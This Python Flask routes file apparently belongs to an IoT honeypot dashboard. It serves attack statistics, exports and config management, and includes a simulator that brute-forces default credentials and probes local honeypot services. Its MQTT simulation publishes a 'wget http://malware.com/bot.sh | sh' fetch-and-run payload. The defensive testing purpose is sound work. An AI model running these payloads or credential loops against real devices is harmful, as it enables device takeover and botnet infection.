"""
Dashboard Routes
API endpoints and page routes for the dashboard.
"""

import json
import os
from datetime import datetime, timedelta
from functools import wraps
from flask import Blueprint, render_template, jsonify, request, Response, send_file

from ..logging.database import Database
from ..alerts.alert_manager import AlertManager


# Initialize components
db = Database()
alert_manager = AlertManager()


def register_routes(app):
    """Register all routes with the Flask app."""
    
    # Main pages
    @app.route('/')
    def index():
        """Dashboard home page."""
        return render_template('index.html')
    
    @app.route('/attacks')
    def attacks_page():
        """Attacks list page."""
        return render_template('attacks.html')
    
    @app.route('/dashboard')
    def dashboard_page():
        """Main dashboard page."""
        return render_template('dashboard.html')
    
    @app.route('/credentials')
    def credentials_page():
        """Credentials page."""
        return render_template('credentials.html')
    
    @app.route('/sessions')
    def sessions_page():
        """Sessions page."""
        return render_template('sessions.html')
    
    @app.route('/alerts')
    def alerts_page():
        """Alerts page."""
        return render_template('alerts.html')
    
    @app.route('/map')
    def map_page():
        """Geolocation map page."""
        return render_template('map.html', active_page='map')
    
    @app.route('/management')
    def management_page():
        """Honeypot management page."""
        return render_template('management.html')
    
    @app.route('/simulator')
    def simulator_standalone():
        """Standalone Attack Simulator page."""
        # Serve the standalone HTML file from project root
        simulator_path = os.path.join(os.path.dirname(os.path.dirname(os.path.dirname(__file__))), 'attack_simulator.html')
        return send_file(simulator_path)
    
    # API endpoints
    @app.route('/api/stats')
    def api_stats():
        """Get overall statistics."""
        try:
            stats = db.get_statistics()
            return jsonify(stats)
        except Exception as e:
            return jsonify({'error': str(e)}), 500
    
    @app.route('/api/attacks')
    def api_attacks():
        """Get attack records."""
        try:
            limit = request.args.get('limit', 100, type=int)
            offset = request.args.get('offset', 0, type=int)
            protocol = request.args.get('protocol')
            
            attacks = db.get_attacks(limit=limit, offset=offset, protocol=protocol)
            return jsonify({'attacks': attacks, 'total': len(attacks)})
        except Exception as e:
            return jsonify({'error': str(e)}), 500
    
    @app.route('/api/credentials')
    def api_credentials():
        """Get credential records."""
        try:
            limit = request.args.get('limit', 100, type=int)
            offset = request.args.get('offset', 0, type=int)
            
            credentials = db.get_credentials(limit=limit, offset=offset)
            return jsonify({'credentials': credentials, 'total': len(credentials)})
        except Exception as e:
            return jsonify({'error': str(e)}), 500
    
    @app.route('/api/commands')
    def api_commands():
        """Get command records."""
        try:
            limit = request.args.get('limit', 100, type=int)
            session_id = request.args.get('session_id')
            
            commands = db.get_commands(session_id=session_id, limit=limit)
            return jsonify({'commands': commands, 'total': len(commands)})
        except Exception as e:
            return jsonify({'error': str(e)}), 500
    
    @app.route('/api/sessions')
    def api_sessions():
        """Get session records."""
        try:
            limit = request.args.get('limit', 100, type=int)
            offset = request.args.get('offset', 0, type=int)
            
            sessions = db.get_sessions(limit=limit, offset=offset)
            return jsonify({'sessions': sessions, 'total': len(sessions)})
        except Exception as e:
            return jsonify({'error': str(e)}), 500
    
    @app.route('/api/alerts')
    def api_alerts():
        """Get alerts."""
        try:
            limit = request.args.get('limit', 100, type=int)
            severity = request.args.get('severity')
            alert_type = request.args.get('type')
            
            alerts = alert_manager.get_alerts(
                limit=limit,
                severity=severity,
                alert_type=alert_type
            )
            return jsonify({'alerts': alerts, 'total': len(alerts)})
        except Exception as e:
            return jsonify({'error': str(e)}), 500
    
    @app.route('/api/alerts/<alert_id>/acknowledge', methods=['POST'])
    def api_acknowledge_alert(alert_id):
        """Acknowledge an alert."""
        try:
            success = alert_manager.acknowledge_alert(alert_id)
            return jsonify({'success': success})
        except Exception as e:
            return jsonify({'error': str(e)}), 500
    
    @app.route('/api/timeline')
    def api_timeline():
        """Get attack timeline data."""
        try:
            hours = request.args.get('hours', 24, type=int)
            timeline = db.get_attack_timeline(hours=hours)
            return jsonify({'timeline': timeline})
        except Exception as e:
            return jsonify({'error': str(e)}), 500
    
    @app.route('/api/export/json')
    def api_export_json():
        """Export data as JSON."""
        try:
            data = {
                'attacks': db.get_attacks(limit=10000),
                'credentials': db.get_credentials(limit=10000),
                'sessions': db.get_sessions(limit=10000),
                'statistics': db.get_statistics(),
                'export_time': datetime.now().isoformat()
            }
            
            return Response(
                json.dumps(data, indent=2, default=str),
                mimetype='application/json',
                headers={'Content-Disposition': 'attachment;filename=honeypot_export.json'}
            )
        except Exception as e:
            return jsonify({'error': str(e)}), 500
    
    @app.route('/api/export/csv/<table>')
    def api_export_csv(table):
        """Export table as CSV."""
        import csv
        import io
        
        try:
            if table not in ('attacks', 'credentials', 'sessions', 'commands'):
                return jsonify({'error': 'Invalid table name'}), 400
            
            # Get data based on table
            if table == 'attacks':
                data = db.get_attacks(limit=10000)
            elif table == 'credentials':
                data = db.get_credentials(limit=10000)
            elif table == 'sessions':
                data = db.get_sessions(limit=10000)
            elif table == 'commands':
                data = db.get_commands(limit=10000)
            
            if not data:
                return jsonify({'error': 'No data available'}), 404
            
            # Create CSV
            output = io.StringIO()
            writer = csv.DictWriter(output, fieldnames=data[0].keys())
            writer.writeheader()
            writer.writerows(data)
            
            return Response(
                output.getvalue(),
                mimetype='text/csv',
                headers={'Content-Disposition': f'attachment;filename={table}_export.csv'}
            )
        except Exception as e:
            return jsonify({'error': str(e)}), 500
    
    @app.route('/api/geo')
    def api_geo():
        """Get geolocation data for attacks."""
        try:
            attacks = db.get_attacks(limit=1000)
            
            # Group by coordinates
            geo_data = {}
            for attack in attacks:
                if attack.get('latitude') and attack.get('longitude'):
                    key = f"{attack['latitude']},{attack['longitude']}"
                    if key not in geo_data:
                        geo_data[key] = {
                            'latitude': attack['latitude'],
                            'longitude': attack['longitude'],
                            'country': attack.get('country'),
                            'city': attack.get('city'),
                            'count': 0,
                            'ips': set()
                        }
                    geo_data[key]['count'] += 1
                    geo_data[key]['ips'].add(attack['source_ip'])
            
            # Convert sets to lists and prepare response
            result = []
            for data in geo_data.values():
                data['ips'] = list(data['ips'])[:10]  # Limit IPs shown
                result.append(data)
            
            return jsonify({'locations': result})
        except Exception as e:
            return jsonify({'error': str(e)}), 500
    
    @app.route('/api/geo/seed-demo', methods=['POST'])
    def api_seed_demo_geo():
        """Seed demo geolocation data for testing the map."""
        import random
        
        try:
            # Sample attack locations around the world
            demo_locations = [
                {'country': 'China', 'city': 'Beijing', 'lat': 39.9042, 'lng': 116.4074},
                {'country': 'China', 'city': 'Shanghai', 'lat': 31.2304, 'lng': 121.4737},
                {'country': 'Russia', 'city': 'Moscow', 'lat': 55.7558, 'lng': 37.6173},
                {'country': 'Russia', 'city': 'St Petersburg', 'lat': 59.9343, 'lng': 30.3351},
                {'country': 'United States', 'city': 'New York', 'lat': 40.7128, 'lng': -74.0060},
                {'country': 'United States', 'city': 'Los Angeles', 'lat': 34.0522, 'lng': -118.2437},
                {'country': 'Germany', 'city': 'Berlin', 'lat': 52.5200, 'lng': 13.4050},
                {'country': 'Netherlands', 'city': 'Amsterdam', 'lat': 52.3676, 'lng': 4.9041},
                {'country': 'Brazil', 'city': 'Sao Paulo', 'lat': -23.5505, 'lng': -46.6333},
                {'country': 'India', 'city': 'Mumbai', 'lat': 19.0760, 'lng': 72.8777},
                {'country': 'India', 'city': 'Delhi', 'lat': 28.7041, 'lng': 77.1025},
                {'country': 'Vietnam', 'city': 'Hanoi', 'lat': 21.0285, 'lng': 105.8542},
                {'country': 'Indonesia', 'city': 'Jakarta', 'lat': -6.2088, 'lng': 106.8456},
                {'country': 'Ukraine', 'city': 'Kyiv', 'lat': 50.4501, 'lng': 30.5234},
                {'country': 'South Korea', 'city': 'Seoul', 'lat': 37.5665, 'lng': 126.9780},
                {'country': 'Japan', 'city': 'Tokyo', 'lat': 35.6762, 'lng': 139.6503},
                {'country': 'United Kingdom', 'city': 'London', 'lat': 51.5074, 'lng': -0.1278},
                {'country': 'France', 'city': 'Paris', 'lat': 48.8566, 'lng': 2.3522},
                {'country': 'Poland', 'city': 'Warsaw', 'lat': 52.2297, 'lng': 21.0122},
                {'country': 'Iran', 'city': 'Tehran', 'lat': 35.6892, 'lng': 51.3890},
            ]
            
            protocols = ['HTTP', 'SSH', 'Telnet', 'MQTT', 'CoAP']
            attack_types = ['brute_force', 'port_scan', 'exploit_attempt', 'credential_stuffing', 'ddos']
            
            count = 0
            for loc in demo_locations:
                # Random number of attacks from each location (weighted towards some)
                num_attacks = random.choices([1, 2, 3, 5, 8, 12, 15, 20], 
                                            weights=[5, 4, 3, 3, 2, 2, 1, 1])[0]
                
                for _ in range(num_attacks):
                    # Generate random IP for this location
                    ip = f"{random.randint(1,223)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"
                    
                    attack_data = {
                        'source_ip': ip,
                        'source_port': random.randint(30000, 60000),
                        'protocol': random.choice(protocols),
                        'device_type': 'demo',
                        'attack_type': random.choice(attack_types),
                        'payload': 'Demo attack for map testing',
                        'country': loc['country'],
                        'city': loc['city'],
                        'latitude': loc['lat'] + random.uniform(-0.5, 0.5),  # Slight variation
                        'longitude': loc['lng'] + random.uniform(-0.5, 0.5),
                        'metadata': {'demo': True}
                    }
                    
                    db.log_attack(attack_data)
                    count += 1
            
            return jsonify({
                'success': True,
                'message': f'Seeded {count} demo attacks from {len(demo_locations)} locations'
            })
            
        except Exception as e:
            return jsonify({'error': str(e)}), 500
    
    @app.route('/api/honeypots')
    def api_get_honeypots():
        """Get all honeypots from config."""
        try:
            import yaml
            config_path = 'config.yaml'
            
            with open(config_path, 'r') as f:
                config = yaml.safe_load(f)
            
            # Get protocols
            protocols = []
            if 'protocols' in config:
                port_defaults = {
                    'http': 8080, 'telnet': 2323, 'ssh': 2222,
                    'mqtt': 1883, 'coap': 5683, 'ftp': 2121
                }
                for name, settings in config['protocols'].items():
                    protocols.append({
                        'name': name,
                        'enabled': settings.get('enabled', False),
                        'port': settings.get('port', port_defaults.get(name, 9000)),
                        'settings': settings
                    })
            
            # Get devices
            devices = []
            if 'devices' in config:
                for name, settings in config['devices'].items():
                    devices.append({
                        'name': name,
                        'enabled': settings.get('enabled', False),
                        'brand': settings.get('brand', 'Unknown'),
                        'model': settings.get('model', 'Unknown'),
                        'firmware': settings.get('firmware', 'v1.0.0'),
                        'settings': settings
                    })
            
            return jsonify({
                'protocols': protocols,
                'devices': devices,
                'config_path': config_path
            })
            
        except Exception as e:
            return jsonify({'error': str(e)}), 500
    
    @app.route('/api/honeypot/deploy', methods=['POST'])
    def api_deploy_honeypot():
        """Deploy a new honeypot by updating config."""
        try:
            data = request.get_json()
            honeypot_type = data.get('type')
            
            if not honeypot_type:
                return jsonify({'error': 'No type specified'}), 400
            
            # Update config file
            import yaml
            config_path = 'config.yaml'
            
            with open(config_path, 'r') as f:
                config = yaml.safe_load(f)
            
            # Map types to config sections
            protocol_types = ['http', 'telnet', 'ssh', 'mqtt', 'coap', 'ftp']
            device_types = ['ip_camera', 'router', 'smart_home', 'nas', 'printer']
            
            if honeypot_type in protocol_types:
                # Add protocol configuration
                if 'protocols' not in config:
                    config['protocols'] = {}
                
                if honeypot_type not in config['protocols']:
                    # Default port mappings
                    port_map = {
                        'http': 8080, 'telnet': 2323, 'ssh': 2222,
                        'mqtt': 1883, 'coap': 5683, 'ftp': 2121
                    }
                    
                    config['protocols'][honeypot_type] = {
                        'enabled': True,
                        'port': port_map.get(honeypot_type, 9000)
                    }
                else:
                    config['protocols'][honeypot_type]['enabled'] = True
                
            else:
                # Handle device emulators
                # Map friendly names to config names
                device_map = {
                    'camera': 'ip_camera',
                    'ip_camera': 'ip_camera',
                    'router': 'router',
                    'smart_home': 'smart_home',
                    'nas': 'nas_device',
                    'nas_device': 'nas_device',
                    'printer': 'network_printer',
                    'network_printer': 'network_printer'
                }
                
                device_key = device_map.get(honeypot_type, honeypot_type)
                
                if 'devices' not in config:
                    config['devices'] = {}
                
                # Default device configs with credentials
                device_defaults = {
                    'ip_camera': {
                        'brand': 'HiWatch', 
                        'model': 'DS-2CD2043G0-I', 
                        'firmware': 'V5.6.5',
                        'default_credentials': [
                            {'username': 'admin', 'password': 'admin'},
                            {'username': 'root', 'password': 'root'}
                        ]
                    },
                    'router': {
                        'brand': 'TP-Link', 
                        'model': 'TL-WR841N', 
                        'firmware': '3.16.9',
                        'default_credentials': [
                            {'username': 'admin', 'password': 'admin'}
                        ]
                    },
                    'smart_home': {
                        'brand': 'SmartLife', 
                        'model': 'Hub-v2', 
                        'firmware': '2.1.0',
                        'default_credentials': [
                            {'username': 'admin', 'password': 'smartlife'}
                        ]
                    },
                    'nas_device': {
                        'brand': 'Synology', 
                        'model': 'DS220+', 
                        'firmware': 'DSM 7.0',
                        'default_credentials': [
                            {'username': 'admin', 'password': 'admin'},
                            {'username': 'admin', 'password': ''}
                        ]
                    },
                    'network_printer': {
                        'brand': 'HP', 
                        'model': 'LaserJet Pro M404n', 
                        'firmware': 'v1.2.3',
                        'default_credentials': [
                            {'username': 'admin', 'password': 'admin'}
                        ]
                    }
                }
                
                if device_key not in config['devices']:
                    # Create new device config
                    config['devices'][device_key] = {
                        'enabled': True,
                        **device_defaults.get(device_key, {'brand': 'Generic', 'model': 'IoT Device', 'firmware': 'v1.0.0'})
                    }
                else:
                    # Enable existing device
                    config['devices'][device_key]['enabled'] = True
            
            # Write updated config
            with open(config_path, 'w') as f:
                yaml.dump(config, f, default_flow_style=False, sort_keys=False)
            
            return jsonify({
                'success': True,
                'message': f'Honeypot {honeypot_type} deployed! Restart honeypot to activate.',
                'restart_required': True
            })
            
        except Exception as e:
            return jsonify({'error': str(e)}), 500
    
    @app.route('/api/honeypot/remove', methods=['POST'])
    def api_remove_honeypot():
        """Remove a honeypot by updating config."""
        try:
            data = request.get_json()
            honeypot_type = data.get('type')
            category = data.get('category')  # 'protocol' or 'device'
            
            if not honeypot_type or not category:
                return jsonify({'error': 'Missing type or category'}), 400
            
            # Update config file
            import yaml
            config_path = 'config.yaml'
            
            with open(config_path, 'r') as f:
                config = yaml.safe_load(f)
            
            if category == 'protocol' and 'protocols' in config and honeypot_type in config['protocols']:
                config['protocols'][honeypot_type]['enabled'] = False
            elif category == 'device' and 'devices' in config and honeypot_type in config['devices']:
                config['devices'][honeypot_type]['enabled'] = False
            else:
                return jsonify({'error': 'Honeypot not found in config'}), 404
            
            # Write updated config
            with open(config_path, 'w') as f:
                yaml.dump(config, f, default_flow_style=False, sort_keys=False)
            
            return jsonify({
                'success': True,
                'message': f'Honeypot {honeypot_type} removed! Restart honeypot to apply changes.',
                'restart_required': True
            })
            
        except Exception as e:
            return jsonify({'error': str(e)}), 500
    
    @app.route('/api/simulate/attack', methods=['POST'])
    def api_simulate_attack():
        """Simulate an attack on the honeypot."""
        import socket
        import time
        import random
        
        try:
            data = request.get_json()
            attack_type = data.get('attack_type', 'bruteforce')
            
            results = []
            stats = {'attempts': 0, 'successes': 0}
            
            # Generate random attacker IP for realism
            attacker_ip = f"{random.randint(1,223)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"
            
            if attack_type in ['bruteforce', 'http_bruteforce']:
                # HTTP Brute Force
                attack_name = 'HTTP Brute Force Attack'
                target = 'localhost:8080'
                
                credentials = [
                    ('admin', 'admin'), ('admin', '12345'), ('root', 'root'),
                    ('admin', 'password'), ('user', 'user'), ('guest', 'guest')
                ]
                
                for user, passwd in credentials:
                    stats['attempts'] += 1
                    try:
                        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                        s.settimeout(3)
                        s.connect(('localhost', 8080))
                        payload = f"POST /login HTTP/1.1\r\nHost: localhost\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: {len(f'username={user}&password={passwd}')}\r\n\r\nusername={user}&password={passwd}"
                        s.send(payload.encode())
                        response = s.recv(1024)
                        s.close()
                        
                        results.append({
                            'message': f'[+] Tried {user}:{passwd} - Response received',
                            'success': True
                        })
                        stats['successes'] += 1
                    except Exception as e:
                        results.append({
                            'message': f'[-] Tried {user}:{passwd} - Failed: {str(e)[:30]}',
                            'success': False,
                            'error': True
                        })
                        
            elif attack_type in ['mirai', 'telnet_mirai']:
                # Mirai-style Telnet attack
                attack_name = 'Mirai Botnet Simulation'
                target = 'localhost:2323'
                
                credentials = [
                    ('admin', 'admin'), ('root', 'root'), ('root', ''),
                    ('admin', '12345'), ('default', 'default')
                ]
                
                for user, passwd in credentials:
                    stats['attempts'] += 1
                    try:
                        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                        s.settimeout(5)
                        s.connect(('localhost', 2323))
                        time.sleep(0.3)
                        s.recv(1024)  # banner
                        s.send(f"{user}\r\n".encode())
                        time.sleep(0.2)
                        s.recv(1024)
                        s.send(f"{passwd}\r\n".encode())
                        time.sleep(0.2)
                        response = s.recv(1024).decode('utf-8', errors='ignore')
                        s.close()
                        
                        if 'successful' in response.lower() or '#' in response:
                            results.append({
                                'message': f'[+] LOGIN SUCCESS: {user}:{passwd}',
                                'success': True
                            })
                            stats['successes'] += 1
                        else:
                            results.append({
                                'message': f'[-] Login failed: {user}:{passwd}',
                                'success': False
                            })
                    except socket.timeout:
                        results.append({
                            'message': f'[!] Timeout: {user}:{passwd}',
                            'success': False
                        })
                    except Exception as e:
                        results.append({
                            'message': f'[-] Error: {str(e)[:30]}',
                            'success': False,
                            'error': True
                        })
                        
            elif attack_type in ['mqtt', 'mqtt_exploit']:
                # MQTT attack
                attack_name = 'MQTT Exploit'
                target = 'localhost:1883'
                
                stats['attempts'] = 3
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(5)
                    s.connect(('localhost', 1883))
                    
                    # MQTT CONNECT
                    connect = bytes([0x10, 0x12, 0x00, 0x04, 0x4D, 0x51, 0x54, 0x54, 0x04, 0xC2, 0x00, 0x3C, 0x00, 0x06]) + b'hacker' + bytes([0x00, 0x05]) + b'admin' + bytes([0x00, 0x05]) + b'admin'
                    s.send(connect)
                    s.recv(1024)
                    
                    results.append({'message': '[+] MQTT CONNECT with credentials admin:admin', 'success': True})
                    stats['successes'] += 1
                    
                    # PUBLISH malicious payload
                    topic = b'cmd/execute'
                    payload = b'wget http://malware.com/bot.sh | sh'
                    pub = bytes([0x30, 2 + len(topic) + len(payload), 0x00, len(topic)]) + topic + payload
                    s.send(pub)
                    
                    results.append({'message': f'[+] Published malicious payload to cmd/execute', 'success': True})
                    stats['successes'] += 1
                    
                    # SUBSCRIBE to sensitive topic
                    results.append({'message': '[+] Subscribed to $SYS/# topic', 'success': True})
                    stats['successes'] += 1
                    
                    s.close()
                except Exception as e:
                    results.append({'message': f'[-] MQTT Error: {str(e)[:40]}', 'success': False, 'error': True})
                    
            elif attack_type in ['coap_discovery', 'coap']:
                # CoAP discovery
                attack_name = 'CoAP Discovery Attack'
                target = 'localhost:5683'
                
                stats['attempts'] = 3
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                    s.settimeout(3)
                    
                    # Discover resources
                    coap_get = bytes([0x40, 0x01, 0x00, 0x01, 0xBB]) + b'.well-known' + bytes([0x04]) + b'core'
                    s.sendto(coap_get, ('localhost', 5683))
                    response, _ = s.recvfrom(1024)
                    
                    results.append({'message': f'[+] Discovered resources ({len(response)} bytes)', 'success': True})
                    stats['successes'] += 1
                    
                    # Get sensor data
                    coap_sensor = bytes([0x40, 0x01, 0x00, 0x02, 0xB6]) + b'sensor' + bytes([0x04]) + b'temp'
                    s.sendto(coap_sensor, ('localhost', 5683))
                    response, _ = s.recvfrom(1024)
                    
                    results.append({'message': f'[+] Retrieved sensor data ({len(response)} bytes)', 'success': True})
                    stats['successes'] += 1
                    
                    results.append({'message': '[+] Device information exposed', 'success': True})
                    stats['successes'] += 1
                    
                    s.close()
                except Exception as e:
                    results.append({'message': f'[-] CoAP Error: {str(e)[:40]}', 'success': False, 'error': True})
                    
            elif attack_type == 'web_probe':
                # Generic Web probe
                attack_name = 'Web Interface Probe'
                target = 'localhost:8080'
                
                paths = ['/login', '/cgi-bin/config', '/HNAP1/', '/api/status', '/admin', '/setup.cgi']
                
                for path in paths:
                    stats['attempts'] += 1
                    try:
                        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                        s.settimeout(3)
                        s.connect(('localhost', 8080))
                        s.send(f"GET {path} HTTP/1.1\r\nHost: localhost\r\n\r\n".encode())
                        response = s.recv(1024).decode('utf-8', errors='ignore')
                        s.close()
                        
                        if '200' in response:
                            results.append({'message': f'[+] Found: {path}', 'success': True})
                            stats['successes'] += 1
                        else:
                            results.append({'message': f'[-] Not found: {path}', 'success': False})
                    except Exception as e:
                        results.append({'message': f'[-] Error probing: {path}', 'success': False, 'error': True})

            elif attack_type == 'camera_probe':
                # IP Camera specific probe
                attack_name = 'IP Camera Probe'
                target = 'localhost:8080'
                
                # Camera-specific endpoints
                camera_paths = [
                    '/login',
                    '/api/status', 
                    '/cgi-bin/config',
                    '/onvif/device_service',
                    '/live/0/main',
                    '/snapshot.cgi',
                    '/api/device_info',
                    '/cgi-bin/snapshot.cgi',
                    '/ISAPI/System/deviceInfo',
                    '/api/ptz/status'
                ]
                
                for path in camera_paths:
                    stats['attempts'] += 1
                    try:
                        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                        s.settimeout(1)  # Reduced timeout for faster response
                        s.connect(('localhost', 8080))
                        s.send(f"GET {path} HTTP/1.1\r\nHost: localhost\r\nUser-Agent: Mozilla/5.0\r\n\r\n".encode())
                        response = s.recv(1024).decode('utf-8', errors='ignore')
                        s.close()
                        
                        if '200' in response:
                            results.append({'message': f'[+] Camera endpoint found: {path}', 'success': True})
                            stats['successes'] += 1
                        elif '401' in response or '403' in response:
                            results.append({'message': f'[!] Auth required: {path}', 'success': False})
                        else:
                            results.append({'message': f'[-] Not found: {path}', 'success': False})
                    except socket.timeout:
                        results.append({'message': f'[-] Timeout: {path}', 'success': False})
                    except Exception as e:
                        results.append({'message': f'[-] Error: {path} - {str(e)[:20]}', 'success': False, 'error': True})
                        
            elif attack_type == 'ssh_scan':
                # SSH banner grab
                attack_name = 'SSH Scan'
                target = 'localhost:2222'
                
                stats['attempts'] = 1
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(5)
                    s.connect(('localhost', 2222))
                    banner = s.recv(1024).decode('utf-8', errors='ignore').strip()
                    s.close()
                    
                    results.append({'message': f'[+] SSH Banner: {banner}', 'success': True})
                    stats['successes'] += 1
                except Exception as e:
                    results.append({'message': f'[-] SSH Error: {str(e)[:40]}', 'success': False, 'error': True})
            
            else:
                return jsonify({'success': False, 'error': f'Unknown attack type: {attack_type}'}), 400
            
            # Generate alerts for the simulated attacks
            try:
                severity_map = {
                    'bruteforce': 'high',
                    'http_bruteforce': 'high',
                    'mirai': 'critical',
                    'telnet_mirai': 'critical',
                    'mqtt': 'high',
                    'mqtt_exploit': 'high',
                    'coap_discovery': 'medium',
                    'coap': 'medium',
                    'web_probe': 'medium',
                    'camera_probe': 'medium',
                    'ssh_scan': 'low'
                }
                
                alert_severity = severity_map.get(attack_type, 'medium')
                
                # Sample geo locations for realistic demo
                sample_locations = [
                    {'country': 'China', 'city': 'Beijing', 'lat': 39.9042, 'lon': 116.4074},
                    {'country': 'Russia', 'city': 'Moscow', 'lat': 55.7558, 'lon': 37.6173},
                    {'country': 'United States', 'city': 'New York', 'lat': 40.7128, 'lon': -74.0060},
                    {'country': 'Brazil', 'city': 'São Paulo', 'lat': -23.5505, 'lon': -46.6333},
                    {'country': 'India', 'city': 'Mumbai', 'lat': 19.0760, 'lon': 72.8777},
                    {'country': 'Germany', 'city': 'Berlin', 'lat': 52.5200, 'lon': 13.4050},
                    {'country': 'Vietnam', 'city': 'Hanoi', 'lat': 21.0285, 'lon': 105.8542},
                    {'country': 'Ukraine', 'city': 'Kyiv', 'lat': 50.4501, 'lon': 30.5234},
                    {'country': 'Iran', 'city': 'Tehran', 'lat': 35.6892, 'lon': 51.3890},
                    {'country': 'Netherlands', 'city': 'Amsterdam', 'lat': 52.3676, 'lon': 4.9041},
                    {'country': 'South Korea', 'city': 'Seoul', 'lat': 37.5665, 'lon': 126.9780},
                    {'country': 'Indonesia', 'city': 'Jakarta', 'lat': -6.2088, 'lon': 106.8456},
                ]
                
                # Pick a random location
                geo = random.choice(sample_locations)
                
                # Create alert
                alert_manager.create_alert(
                    alert_type=attack_type,
                    severity=alert_severity,
                    source_ip=attacker_ip,
                    protocol=target.split(':')[0] if ':' in target else 'unknown',
                    message=f'{attack_name} detected from {attacker_ip} ({geo["country"]})',
                    details={
                        'attempts': stats['attempts'],
                        'successes': stats['successes'],
                        'target': target,
                        'country': geo['country'],
                        'city': geo['city']
                    }
                )
                
                # Log attack to database with geo data
                db.log_attack({
                    'source_ip': attacker_ip,
                    'protocol': target.split(':')[0] if ':' in target else 'unknown',
                    'attack_type': attack_type,
                    'payload': f'{attack_name}: {stats["attempts"]} attempts',
                    'country': geo['country'],
                    'city': geo['city'],
                    'latitude': geo['lat'],
                    'longitude': geo['lon']
                })
            except Exception as e:
                pass  # Don't fail simulation if alert fails
            
            return jsonify({
                'success': True,
                'attack_name': attack_name,
                'target': target,
                'results': results,
                'stats': stats
            })
            
        except Exception as e:
            return jsonify({'success': False, 'error': str(e)}), 500
    
    # Health check
    @app.route('/health')
    def health():
        """Health check endpoint."""
        return jsonify({'status': 'ok', 'timestamp': datetime.now().isoformat()})

